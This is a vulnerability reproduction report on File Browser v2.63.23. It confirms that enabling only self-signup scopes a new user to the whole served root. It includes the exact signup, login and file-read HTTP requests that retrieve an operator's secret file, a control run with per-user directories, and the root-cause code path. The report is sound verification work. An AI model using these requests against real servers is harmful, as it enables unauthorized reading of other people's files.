# REPORT — filebrowser v2.63.23: `--signup` alone scopes a self-registered user to the whole served root

**Refutation condition, stated first:** if with signup enabled and nothing else changed the new user cannot read the marker (403/404), the claim is dead. It could. **Claim CONFIRMED.**

Build: `git worktree add /tmp/fbsrc223 v2.63.23` → `git describe --tags` = `v2.63.23` (e8a388f8 "chore(release): 2.63.23"), `/usr/local/go/bin/go build -o /tmp/fb223 .`. Served root `/tmp/fb223run/root/` contains exactly one file, `OPERATOR-SECRET.txt` = `TOPSECRET` (9 bytes).

## 1. Config flag (config subcommand, not a root flag)

```
$ /tmp/fb223 -c /tmp/fb223run/config.json config set --signup
Sign up:                  true
$ /tmp/fb223 -c /tmp/fb223run/config.json config cat
Sign up:                  true
```
Settings live in `filebrowser.db` beside the cwd; `config.json` stays unused ("No config file used"). `config set` needs a DB first — without it: `/tmp/fb223run/filebrowser.db does not exist. Please run 'filebrowser config init' first.` (exit 1). `config init` was run once, then the flag set.

Startup: `/tmp/fb223 -c /tmp/fb223run/config.json -a 127.0.0.1 -p 8101 -r /tmp/fb223run/root`. The binary itself prints:

```
WARNING: Signup is enabled without createUserDir and the default scope is
WARNING: the server root, so every self-registered user can read, modify and
WARNING: delete all files File Browser serves, including other users' files.
```

## 2. Raw exchanges

Step 4 exactly as briefed (query params, no body) — the handler decodes a JSON body only, so:

```
POST /api/signup?username=eve1&password=Passw0rd!eve1
HTTP/1.1 400 Bad Request
400 Bad Request (EOF)
```

Same endpoint with a JSON body:

```
POST /api/signup   {"username":"eve1","password":"Passw0rd!eve1"}
HTTP/1.1 200 OK
200 OK
```

```
POST /api/login    {"username":"eve1","password":"Passw0rd!eve1"}
HTTP/1.1 200 OK
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VyIjp7ImlkIjoxLCJwZXJtIjp7ImFkbWluIjpmYWxzZSwiZG93bmxvYWQiOnRydWV9LCJ1c2VybmFtZSI6ImV2ZTEifX0...
```

```
GET /api/raw/OPERATOR-SECRET.txt   X-Auth: <token>
HTTP/1.1 200 OK
Content-Disposition: attachment; filename*=utf-8''OPERATOR-SECRET.txt
Content-Length: 9

TOPSECRET
```

`GET /api/resources/` → `{"items":[{"path":"/OPERATOR-SECRET.txt","name":"OPERATOR-SECRET.txt","size":9,...}],"numFiles":1,"path":"/"}`

Server log: `new user: eve1, home dir: [/].`

## 3. Control (`config set --signup --createUserDir`)

```
POST /api/signup   {"username":"eve2",...}   -> HTTP/1.1 200 OK
POST /api/login                              -> 200
GET  /api/raw/OPERATOR-SECRET.txt            -> HTTP/1.1 404 Not Found
GET  /api/resources/                         -> {"items":[],"numFiles":0}
new user: eve2, home dir: [/users/eve2].
/OPERATOR-SECRET.txt: 404 ... lstat /tmp/fb223ctl/root/users/eve2/OPERATOR-SECRET.txt: no such file or directory
```

## 4. Verdict

Confirmed: on stock v2.63.23, `config set --signup` and nothing else leaves the self-registered user's scope at `/` — `settings/dir.go` does `path.Join("/", "")` when `CreateUserDir` is false — so eve1 reads the operator's file with 200 / `TOPSECRET`, while adding `--createUserDir` scopes her to `/users/eve2` and the same read is 404.

Reproduce: binary `/tmp/fb223`, trees `/tmp/fb223run`, `/tmp/fb223ctl`; servers stopped, no listeners remain. The pre-existing build `/home/dsh/fb` (v2.63.23-2-g833d9088) gave identical results.
